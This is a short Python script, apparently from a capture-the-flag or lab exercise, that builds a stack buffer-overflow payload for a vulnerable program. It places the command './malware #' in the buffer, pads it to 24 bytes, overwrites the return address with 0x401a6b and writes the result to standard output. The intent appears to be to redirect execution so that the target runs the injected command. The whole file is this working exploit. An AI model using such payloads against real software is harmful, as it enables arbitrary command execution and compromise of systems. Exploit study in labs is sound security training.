import sys

command = b'./malware #'
padding = b'A' * (24 - len(command))
return_address = (0x401a6b).to_bytes(8, 'little')

payload = command + padding + return_address

sys.stdout.buffer.write(payload)
